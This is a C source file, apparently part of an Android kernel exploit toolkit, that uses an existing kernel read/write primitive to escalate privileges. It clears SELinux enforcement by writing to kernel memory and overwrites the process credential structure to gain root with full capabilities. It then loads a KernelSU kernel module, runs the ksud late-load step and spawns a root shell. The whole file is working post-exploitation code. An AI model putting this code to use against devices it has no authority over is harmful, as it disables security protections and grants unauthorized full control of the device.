#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <dirent.h>
#include <limits.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include "krnlroot.h"

extern char **environ;

#ifndef __NR_finit_module
#define __NR_finit_module 273
#endif

static void sanitize_android_env(void) {
    unsetenv("LD_LIBRARY_PATH");
    unsetenv("LD_PRELOAD");
    setenv("PATH",
           "/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:"
           "/system_ext/bin:/system/bin:/system/xbin:/odm/bin:/vendor/bin:/bin",
           1);
}

static int load_lkm_module(const char *ko_path) {
    char resolved[PATH_MAX] = {0};
    const char *target_ko = realpath(ko_path, resolved) ? resolved : ko_path;

    struct stat st;
    if (stat(target_ko, &st) != 0 || !S_ISREG(st.st_mode)) {
        fprintf(stderr, "[-] Invalid LKM path: %s\n", target_ko);
        return -1;
    }
    int fd = open(target_ko, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        fprintf(stderr, "[-] Open LKM failed: %s\n", strerror(errno));
        return -1;
    }
    long ret = syscall(__NR_finit_module, fd, "", 3);
    int err = errno;
    close(fd);
    if (ret != 0 && err != EEXIST) {
        fprintf(stderr, "[-] finit_module failed (%d): %s\n", err, strerror(err));
        return -1;
    }
    printf("[+] KernelSU LKM active (%s)\n", target_ko);
    return 0;
}

static int find_manager_ksud(char *out_path, size_t max_len) {
    const char *pkgs[] = { "com.rifsxd.ksunext-", "me.weishu.kernelsu-" };
    DIR *dir = opendir("/data/app");
    if (!dir) return -1;

    struct dirent *e;
    while ((e = readdir(dir)) != NULL) {
        if (e->d_name[0] == '.') continue;
        char sub[512];
        if (snprintf(sub, sizeof(sub), "/data/app/%s", e->d_name) >= (int)sizeof(sub)) continue;
        DIR *sdir = opendir(sub);
        if (!sdir) continue;
        struct dirent *p;
        while ((p = readdir(sdir)) != NULL) {
            for (size_t i = 0; i < 2; i++) {
                const char *prefix = *(pkgs + i);
                if (strncmp(p->d_name, prefix, strlen(prefix)) == 0) {
                    int n = snprintf(out_path, max_len, "%s/%s/lib/%s/libksud.so",
                                     sub, p->d_name, KRNL_ARCH_LIB);
                    if (n > 0 && (size_t)n < max_len && access(out_path, X_OK) == 0) {
                        closedir(sdir);
                        closedir(dir);
                        return 0;
                    }
                }
            }
        }
        closedir(sdir);
    }
    closedir(dir);
    return -1;
}

static int elevate_creds(const krnl_target_t *t, const krnl_rw_ops_t *rw) {
    if (krnl_guard_verify_cred(t, rw) != 0) return -1;
    uint32_t zeros[9] = {0};
    if (rw->kwrite(t->current_cred_addr + 4, zeros, sizeof(zeros)) != 0) return -1;
    uint64_t m = t->full_cap_mask ? t->full_cap_mask : 0x000001ffffffffffULL;
    uint64_t caps[5] = { m, m, m, m, m };
    uint32_t off = t->cred_cap_offset ? t->cred_cap_offset : DEFAULT_CRED_CAP_OFF;
    if (rw->kwrite(t->current_cred_addr + off, caps, sizeof(caps)) != 0) return -1;
    (void)setresgid(0, 0, 0);
    (void)setresuid(0, 0, 0);
    return 0;
}

int krnl_elevate_and_handoff(krnl_target_t *target, krnl_rw_ops_t *rw,
                             const char *ko_path, bool spawn_shell) {
    if (getuid() != 0) {
        if (!rw || !rw->initialized || !rw->kwrite) {
            fprintf(stderr, "[-] Kernel R/W primitive not active\n");
            return -1;
        }
        if (IS_VALID_KADDR(target->selinux_state_addr)) {
            if (krnl_guard_verify_selinux(target, rw) != 0) return -1;
            uint8_t perm = 0;
            uint64_t enf_addr = target->selinux_state_addr + target->selinux_enforcing_off;
            if (rw->kwrite(enf_addr, &perm, sizeof(perm)) != 0) return -1;
            printf("[+] SELinux enforcing cleared at 0x%llx\n",
                   (unsigned long long)enf_addr);
        }
        if (elevate_creds(target, rw) != 0) return -1;
    }
    if (getuid() != 0) return -1;
    krnl_guard_disarm();
    printf("[+] Root acquired: uid=%d gid=%d\n", getuid(), getgid());

    if (ko_path && strlen(ko_path) > 0 && load_lkm_module(ko_path) == 0) {
        char ksud[512] = {0};
        if (find_manager_ksud(ksud, sizeof(ksud)) == 0) {
            pid_t pid = fork();
            if (pid == 0) {
                sanitize_android_env();
                execl(ksud, "ksud", "late-load", (char *)NULL);
                _exit(127);
            }
            int st = 0;
            if (pid > 0 && waitpid(pid, &st, 0) > 0 &&
                WIFEXITED(st) && WEXITSTATUS(st) == 0) {
                printf("[+] ksud late-load succeeded (%s)\n", ksud);
            } else {
                fprintf(stderr, "[!] ksud late-load failed (status=%d)\n", st);
            }
        }
    }
    if (spawn_shell) {
        char fallback_sh[PATH_MAX] = {0};
        const char *env_sh = getenv("SHELL");
        if (env_sh && strlen(env_sh) > 0) {
            snprintf(fallback_sh, sizeof(fallback_sh), "%s", env_sh);
        }
        fflush(stdout);
        fflush(stderr);
        sanitize_android_env();
        char *sh1[] = { "/system/bin/sh", NULL };
        execve("/system/bin/sh", sh1, environ);
        char *sh2[] = { "/bin/sh", NULL };
        execve("/bin/sh", sh2, environ);
        if (fallback_sh[0] != '\0') {
            char *sh3[] = { fallback_sh, NULL };
            execve(fallback_sh, sh3, environ);
        }
        fprintf(stderr, "[-] execve shell failed: %s\n", strerror(errno));
        return -1;
    }
    return 0;
}
